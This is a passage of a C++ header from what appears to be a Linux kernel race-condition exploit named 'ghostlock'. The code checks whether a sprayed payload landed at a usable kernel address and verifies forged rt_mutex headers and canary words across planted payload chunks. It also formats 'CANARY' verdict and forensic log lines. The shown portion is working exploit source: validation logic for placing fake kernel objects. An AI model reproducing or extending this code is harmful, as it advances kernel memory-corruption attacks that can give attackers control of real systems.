    [[nodiscard]] inline CanaryVerdict prewalk_canary(const CanaryIn &in) noexcept {
        CanaryVerdict v{};
        /* -- check 1: wrong_region (pure arithmetic; no reads) -- */
        if (in.img_end <= in.img_base) {
            v.reason = CanaryReason::WrongRegion;
            v.why = "span-invalid";
            v.got = in.landed;
            return v;
        }
        if (in.landed == 0) {
            v.reason = CanaryReason::WrongRegion;
            v.why = "null-landing";
            return v;
        }
        if (in.landed < in.img_base) {
            v.reason = CanaryReason::WrongRegion;
            v.why = "below-image";
            v.got = in.landed;
            return v;
        }
        if (in.landed < in.img_end + kCanaryMinImageGap) {
            v.reason = CanaryReason::WrongRegion;
            v.why = "image-adjacent-gap";
            v.got = in.landed;
            return v;
        }
        if (in.direct_map_end > in.img_end && in.landed >= in.direct_map_end) {
            v.reason = CanaryReason::WrongRegion;
            v.why = "above-direct-map";
            v.got = in.landed;
            return v;
        }
        /* -- check 2: slot_recycled (armed slot window, both copies) -- */
        if (in.slot_armed) {
            if (in.plant_buf == nullptr || in.plant_len == 0) {
                v.reason = CanaryReason::SlotRecycled;
                v.why = "buffer-absent";
                v.off = static_cast<std::size_t>(-1);
                return v;
            }
            const std::size_t local = memory::rt_mutex_plant_buf_off(
                    in.slot_va, in.page_base, in.payload_delta);
            /* The window must fit inside ONE chunk copy (the planter's own
             * bounds contract: plant_rt_mutex refuses lock_off + 0x40 past
             * the chunk) AND be representable in the supplied buffer. */
            if (local + 0x40 > attack::kPayloadChunkSize ||
                in.plant_len < attack::kPayloadChunks * attack::kPayloadChunkSize) {
                v.reason = CanaryReason::SlotRecycled;
                v.why = "window-unrepresentable";
                v.off = static_cast<std::size_t>(-1);
                return v;
            }
            /* Rebuilt from the build_rt_mutex_header field contract
             * {wait_lock=0, rb_root.rb_node=node, rb_leftmost=0, owner=0} +
             * the plant_rt_mutex canary tail (+0x20..+0x38). prewalk_canary_test
             * pins these expectations against the REAL builder output, so the
             * two formulas cannot drift silently. */
            const std::uint64_t expect[8] = {
                    0,
                    in.slot_node_va,
                    0,
                    0,
                    canary_expect_word(local + 0x20, in.payload_delta),
                    canary_expect_word(local + 0x28, in.payload_delta),
                    canary_expect_word(local + 0x30, in.payload_delta),
                    canary_expect_word(local + 0x38, in.payload_delta),
            };
            for (std::size_t c = 0; c < attack::kPayloadChunks; c++) {
                const std::size_t gbase =
                        local + c * attack::kPayloadChunkSize;
                for (std::size_t j = 0; j < 8; j++) {
                    const std::size_t off = gbase + j * 8;
                    const std::uint64_t got =
                            canary_load_word(in.plant_buf, off);
                    if (got != expect[j]) {
                        v.reason = CanaryReason::SlotRecycled;
                        v.why = canary_word_recycled(got)
                                        ? "recycled-signature"
                                        : "plant-mismatch";
                        v.off = off;
                        v.want = expect[j];
                        v.got = got;
                        return v;
                    }
                }
            }
        }
        /* -- check 3: foreign_neighbor (edge bands, both copies) -- */
        if (in.plant_buf == nullptr ||
            in.plant_len < attack::kPayloadChunks * attack::kPayloadChunkSize) {
            v.reason = CanaryReason::ForeignNeighbor;
            v.why = "buffer-absent";
            v.off = static_cast<std::size_t>(-1);
            return v;
        }
        constexpr std::size_t kBands[2][2] = {
                {kCanaryBandHeadLo, kCanaryBandHeadHi},
                {kCanaryBandTailLo, kCanaryBandTailHi},
        };
        for (std::size_t c = 0; c < attack::kPayloadChunks; c++) {
            for (const auto &band : kBands) {
                for (std::size_t o = band[0]; o + 8 <= band[1]; o += 8) {
                    const std::size_t off =
                            c * attack::kPayloadChunkSize + o;
                    const std::uint64_t want =
                            canary_expect_word(o, in.payload_delta);
                    const std::uint64_t got =
                            canary_load_word(in.plant_buf, off);
                    if (got != want) {
                        v.reason = CanaryReason::ForeignNeighbor;
                        v.why = "stamp-mismatch";
                        v.off = off;
                        v.want = want;
                        v.got = got;
                        return v;
                    }
                }
            }
        }
        v.ok = true;
        return v;
    }

    /* The mandated durable line (glue prints it via pr_info, which prefixes
     * "[*] "):
     *   CANARY verdict=bad reason=<token> landed=%016llx img_end=%016llx
     *   CANARY verdict=ok  landed=%016llx img_end=%016llx
     * Returns the length snprintf INTENDED to write (standard semantics; a
     * too-small cap truncates in-buffer and NUL-terminates safely). */
    inline constexpr std::size_t kCanaryStampCap = 128;

    [[nodiscard]] inline std::size_t canary_stamp_line(char *out,
            std::size_t cap, const CanaryVerdict &v, std::uintptr_t landed,
            std::uintptr_t img_end) noexcept {
        if (out == nullptr || cap == 0) return 0;
        int n;
        if (v.ok) {
            n = snprintf(out, cap,
                         "CANARY verdict=ok landed=%016llx img_end=%016llx",
                         static_cast<unsigned long long>(landed),
                         static_cast<unsigned long long>(img_end));
        } else {
            n = snprintf(out, cap,
                         "CANARY verdict=bad reason=%s landed=%016llx "
                         "img_end=%016llx",
                         canary_reason_token(v.reason),
                         static_cast<unsigned long long>(landed),
                         static_cast<unsigned long long>(img_end));
        }
        return n < 0 ? 0 : static_cast<std::size_t>(n);
    }

    /* Auxiliary forensic line (glue prints it via pr_warning, "[-] " prefix):
     * the landmark context + offending word for device analysis. Additive -
     * it never replaces the mandated line. */
    inline constexpr std::size_t kCanaryDetailCap = 320;

    [[nodiscard]] inline std::size_t canary_detail_line(char *out,
            std::size_t cap, const CanaryVerdict &v,
            const CanaryIn &in) noexcept {
        if (out == nullptr || cap == 0) return 0;
        const int n = snprintf(out, cap,
                               "CANARY detail reason=%s why=%s "
                               "landed=%016llx img_base=%016zx img_end=%016zx "
                               "min_gap_ok=%016llx direct_map_end=%016zx "
                               "slot=%016zx off=%zu want=%016llx got=%016llx",
                               canary_reason_token(v.reason),
                               v.why != nullptr && v.why[0] != '\0' ? v.why
                                                                    : "-",
                               static_cast<unsigned long long>(in.landed),
                               in.img_base, in.img_end,
                               static_cast<unsigned long long>(
                                       in.img_end + kCanaryMinImageGap),
                               in.direct_map_end, in.slot_va, v.off,
                               static_cast<unsigned long long>(v.want),
                               static_cast<unsigned long long>(v.got));
        return n < 0 ? 0 : static_cast<std::size_t>(n);
    }

} // namespace ghostlock::walkreplay

#endif // GHOSTLOCK_RACE_WALK_REPLAY_HPP
